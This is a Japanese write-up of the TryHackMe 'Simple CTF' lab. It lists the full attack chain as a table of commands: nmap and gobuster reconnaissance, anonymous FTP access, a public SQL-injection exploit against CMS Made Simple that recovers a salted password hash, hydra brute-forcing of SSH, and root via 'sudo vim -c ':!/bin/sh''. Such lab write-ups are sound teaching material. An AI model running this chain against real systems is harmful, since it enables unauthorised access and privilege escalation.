# \[THM:Simple CTF\]にチャレンジ

**Date:** 2025-01-09 14:01:48

以下、与えられた脆弱性のあるマシーンに対して、実行してみたフローと詳細の内容になります。このやり方ですべて解答することができました。

![](./images/2025_01_02a2dc5a.png)

<table>
<colgroup>
<col style="width: 25%" />
<col style="width: 25%" />
<col style="width: 25%" />
<col style="width: 25%" />
</colgroup>
<tbody>
<tr class="odd">
<td>①</td>
<td>namp</td>
<td>nmap -p- -Pn -T4 -sV -sC &lt;IP&gt;</td>
<td>21/tcp ftp vsftpd 3.0.3<br />
80/tcp http Apache httpd 2.4.18<br />
2222/tpc ssh OpenSSH 7.2p2 Ubuntu 4ubuntu2.8</td>
</tr>
<tr class="even">
<td></td>
<td></td>
<td>nmap --script vuln &lt;IP&gt;</td>
<td>いくつかcveが見つかる。<br />
CVE-2011-1002<br />
CVE-2007-6750</td>
</tr>
<tr class="odd">
<td>②</td>
<td>ブラウザ</td>
<td>http://&lt;IP&gt;</td>
<td>Apache2のデフォルトページが表示されている。<br />
バージョン等は①で確認済み。</td>
</tr>
<tr class="even">
<td>③</td>
<td>ftp</td>
<td>ftp &lt;IP&gt;</td>
<td>anonymousでパスワード無しでログインできる。<br />
pubディレクトリの中に、ForMitch.txtというファイルが存在。<br />
ファイル名から、mitchというユーザーの存在を推測。<br />
中には、「パスワードが簡単すぎる！システムユーザーのパスワードまで一緒なんて！」とコメントが</td>
</tr>
<tr class="odd">
<td>④</td>
<td>gobuster</td>
<td>obuster dir -u &lt;IP&gt; -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt</td>
<td>simpleといディレクトリが見つかる。</td>
</tr>
<tr class="even">
<td>⑤</td>
<td>ブラウザ</td>
<td>http://&lt;IP&gt;/simple</td>
<td>CMS Made simpleの、CMSを利用していることが判明。クリックによりログインページも見つかる。<br />
CMSのバージョンは、2.2.8ということも目視できる。</td>
</tr>
<tr class="odd">
<td>⑥</td>
<td>searchsploit</td>
<td>searchsploit cms made simple 2.2</td>
<td>たくさんのエクスプリとコードが見つかる。いくつか実行。SQLiがうまくいった。</td>
</tr>
<tr class="even">
<td></td>
<td></td>
<td>python /usr/share/exploitdb/exploits/php/webapps/46635.py -u http://&lt;IP&gt;/simple</td>
<td>エクスプロイトコードを実行。以下の結果を獲得。<br />
[+] Salt for password found: 1dac0d92e9fa6bb2<br />
[+] Username found: mitch<br />
[+] Email found: admin@admin.com<br />
[+] Password found: 0c01f4468bd75d7a84c7eb73846e8d96<br />
<br />
パスワードが2つ見つかっているが、どちらもSaltがかかっていて、johnでもhashcatでも解析不能。<br />
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt<br />
hashcat hash.txt /usr/share/wordlists/rockyou.txt<br />
<br />
しかしユーザー名は判明。</td>
</tr>
<tr class="odd">
<td>⑦</td>
<td>hydra</td>
<td>hydra -l mitch -P /usr/share/wordlists/rockyou.txt -s 2222 ssh://&lt;IP&gt;</td>
<td>これにより、sshのパスワードが判明した。</td>
</tr>
<tr class="even">
<td>⑧</td>
<td>ssh</td>
<td>ssh -p mitch@&lt;IP&gt;</td>
<td>mitchでログインができる。</td>
</tr>
<tr class="odd">
<td>⑨</td>
<td>sudo</td>
<td>sudo -l</td>
<td>sudo権限が付与されているコマンドを確認。vimが見つかった。</td>
</tr>
<tr class="even">
<td></td>
<td></td>
<td><code>sudo vim -c ':!/bin/sh'</code></td>
<td>[GTFOBins](https://gtfobins.github.io/) をたよりに、権限昇格を実行。これで、/rootのディレクトリも見れるようになった。</td>
</tr>
</tbody>
</table>

個人的には、searchsploitからの `cms made simple` 、そしてそのexploitの実行の部分がなんだか、無理やり感を感じた。他にスマートな方法はないか気になる。
